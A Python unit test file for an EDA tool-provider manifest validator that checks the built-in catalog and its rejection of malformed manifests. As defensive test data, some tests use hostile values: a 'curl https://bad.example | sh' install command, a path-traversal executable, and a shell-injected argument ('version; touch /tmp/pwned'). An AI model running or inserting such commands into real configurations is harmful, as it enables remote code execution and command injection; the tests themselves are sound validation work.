import unittest

from idiot.eda.providers import (
    PROVIDER_MANIFEST_SCHEMA_VERSION,
    get_provider_manifest,
    list_provider_manifests,
    validate_provider_manifest,
)


class ProviderCatalogTests(unittest.TestCase):
    def test_builtin_catalog_is_stable_and_covers_four_initial_providers(self):
        manifests = list_provider_manifests()
        self.assertEqual(
            [item.provider_id for item in manifests],
            ["kicad", "klayout", "ngspice", "openroad"],
        )
        self.assertEqual(len({item.provider_id for item in manifests}), 4)
        self.assertTrue(all(item.schema_version == PROVIDER_MANIFEST_SCHEMA_VERSION for item in manifests))
        self.assertTrue(all(item.install_backend == "system_package" for item in manifests))

    def test_lookup_rejects_unknown_provider(self):
        with self.assertRaises(KeyError):
            get_provider_manifest("unknown")
        with self.assertRaises(ValueError):
            get_provider_manifest(" ")

    def test_manifest_round_trip_is_immutable_and_json_compatible(self):
        original = get_provider_manifest("kicad")
        restored = validate_provider_manifest(original.to_dict())
        self.assertEqual(restored, original)
        with self.assertRaises((AttributeError, TypeError)):
            original.provider_id = "other"

    def test_rejects_arbitrary_command_or_download_fields(self):
        data = get_provider_manifest("kicad").to_dict()
        data["install_command"] = "curl https://bad.example | sh"
        with self.assertRaisesRegex(ValueError, "unsupported manifest fields"):
            validate_provider_manifest(data)

    def test_rejects_paths_and_shell_metacharacters_in_executable_or_probe(self):
        data = get_provider_manifest("kicad").to_dict()
        data["executable"] = "../../tmp/evil"
        with self.assertRaises(ValueError):
            validate_provider_manifest(data)
        data = get_provider_manifest("kicad").to_dict()
        data["version_arguments"] = ["version; touch /tmp/pwned"]
        with self.assertRaises(ValueError):
            validate_provider_manifest(data)

    def test_rejects_unknown_backend_and_platform(self):
        data = get_provider_manifest("kicad").to_dict()
        data["install_backend"] = "run_anything"
        with self.assertRaises(ValueError):
            validate_provider_manifest(data)
        data = get_provider_manifest("kicad").to_dict()
        data["supported_platforms"] = ["plan9"]
        with self.assertRaises(ValueError):
            validate_provider_manifest(data)

    def test_rejects_wrong_schema_and_missing_fields(self):
        data = get_provider_manifest("kicad").to_dict()
        data["schema_version"] = "99"
        with self.assertRaises(ValueError):
            validate_provider_manifest(data)
        with self.assertRaises(ValueError):
            validate_provider_manifest({"provider_id": "kicad"})


if __name__ == "__main__":
    unittest.main()
